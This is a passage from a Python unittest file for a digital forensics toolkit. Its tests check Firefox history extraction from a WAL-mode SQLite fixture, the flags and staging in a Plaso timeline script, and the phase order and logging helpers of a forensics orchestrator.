            prof = root / "home/u/.mozilla/firefox/abcd.default"
            prof.mkdir(parents=True)
            db = prof / "places.sqlite"
            conn = sqlite3.connect(str(db))
            conn.execute("CREATE TABLE moz_places (id INTEGER PRIMARY KEY, url TEXT)")
            conn.commit()
            conn.execute("PRAGMA journal_mode=WAL")
            conn.close()
            conn = sqlite3.connect(str(db))
            conn.execute("INSERT INTO moz_places (url) VALUES ('https://example.com')")
            conn.commit()
            # The row lives only in the -wal file while uncheckpointed.
            self.assertNotIn(b"example.com", db.read_bytes())
            self.assertIn(b"example.com", Path(str(db) + "-wal").read_bytes())
            conn.close()

            result = browser_extract(root, Path(td) / "out")
            self.assertEqual(result["history"], 1)

    def test_run_plaso_timeline_optimized_and_no_filters(self) -> None:
        # P1: the shared Plaso runner must use the optimized log2timeline +
        # psort invocation and never filter the evidence tree.
        path = _ROOT / "modules/scanners/run_plaso_timeline.sh"
        self.assertTrue(path.is_file(), "modules/scanners/run_plaso_timeline.sh missing")
        script = path.read_text(encoding="utf-8")

        # Optimized log2timeline flags.
        for token in ("--parsers linux", "--hashers none", "--unattended",
                      "--no_dependencies_check", "PYTHONOPTIMIZE=1"):
            self.assertIn(token, script)

        # Tiered /dev/shm RAM staging (SQLite temp dir staged in RAM).
        self.assertIn("/dev/shm", script)
        self.assertIn("mktemp -d /dev/shm/dfir_plaso_ram.", script)
        self.assertIn("--temporary_directory /plaso_ram/work", script)

        # psort: quiet TUI + ISO-8601 dynamic CSV; never the deprecated l2tcsv.
        self.assertIn("--status_view none", script)
        self.assertIn("-o dynamic", script)
        self.assertNotIn("-o l2tcsv", script)

        # Docker stdout/stderr captured to plaso_console.log (no console spam).
        self.assertIn("plaso_console.log", script)
        self.assertIn('>> "$CONSOLE_LOG" 2>&1', script)

        # Full /data scan: zero artifact/path exclusion filters.
        self.assertNotIn("--artifact_filters", script)
        self.assertNotIn("--partition_filter", script)
        self.assertNotIn("-not -path", script)
        self.assertNotIn("exclude", script.lower())
        self.assertIn('"/data"', script)

    def test_run_full_forensics_defers_and_waits_for_plaso(self) -> None:
        script = (_ROOT / "run_full_forensics.sh").read_text(encoding="utf-8")

        # The orchestrator must defer Plaso to the async pipeline...
        self.assertIn("--defer-plaso", script)
        self.assertIn("ORCH_STAGE2_ARGS+=(--defer-plaso)", script)
        self.assertIn("PLASO_SCAN=", script)
        self.assertIn('"$PLASO_SCAN"', script)

        # ...and must reap the background job (writing the real Module 14 audit
        # row + syncing the timeline.csv row count) right BEFORE apt_indicators
        # consumes the timeline.
        self.assertIn("_wait_plaso", script)
        last_wait = script.rindex("_wait_plaso\n")
        apt_idx = script.index("run_py_module apt_indicators")
        self.assertLess(last_wait, apt_idx,
                        "_wait_plaso must be called before apt_indicators")

        # RAM gate: Plaso must not contend with ClamAV + YARA under 14 GiB.
        self.assertIn("14336", script)
        self.assertIn('"$MEM_AVAIL_MB" -lt 14336', script)

    def test_workflow_phases_and_logging_helpers(self) -> None:
        colors = (_ROOT / "modules/core/colors.sh").read_text(encoding="utf-8")
        # Structured phase/step helpers must be defined in the shared colors lib.
        self.assertIn("log_phase() {", colors)
        self.assertIn("log_section() {", colors)
        self.assertIn("log_phase_banner() {", colors)
        # Under orchestration, log_banner collapses to a compact single line
        # instead of drawing a 3-line "====" wall.
        self.assertIn('[[ "${DFIR_ORCHESTRATED:-0}" == "1" ]]', colors)
        self.assertIn('log_info "[${DFIR_STEP_ID:-SUB}] $msg"', colors)

        script = (_ROOT / "run_full_forensics.sh").read_text(encoding="utf-8")
        # All six phases must be declared with log_phase N 6 in ascending order.
        positions = []
        for n in range(1, 7):
            token = f'log_phase {n} 6 "'
            self.assertIn(token, script)
            positions.append(script.index(token))
        self.assertEqual(positions, sorted(positions),
                         "log_phase 1 6 .. log_phase 6 6 must appear in ascending order")

        # Snapshot provenance (verify_snapshot_timestamp.py) must run BEFORE the
        # attack_timeline.py correlation so the timeline gets the snapshot year.
        self.assertIn('SNAP_TS="$TOOLKIT_ROOT/modules/analyzers/verify_snapshot_timestamp.py"', script)
        self.assertIn('TL_RECON="$TOOLKIT_ROOT/modules/intel/attack_timeline.py"', script)
        snap_call = script.index('run_py_module "5.1" snapshot_timestamp')
        timeline_call = script.index('run_py_module "5.3c" attack_timeline')
        self.assertLess(snap_call, timeline_call,
                        "verify_snapshot_timestamp.py must run before attack_timeline.py")

    def test_network_logs_bruteforce_excludes_accepted_password(self) -> None:
        # E4: successful logins must not be folded into the brute-force report.
        script = (_ROOT / "modules/scanners/scan_network_traffic_logs.sh").read_text(encoding="utf-8")
        self.assertNotIn("accepted password", script)


if __name__ == "__main__":
    unittest.main(verbosity=2)
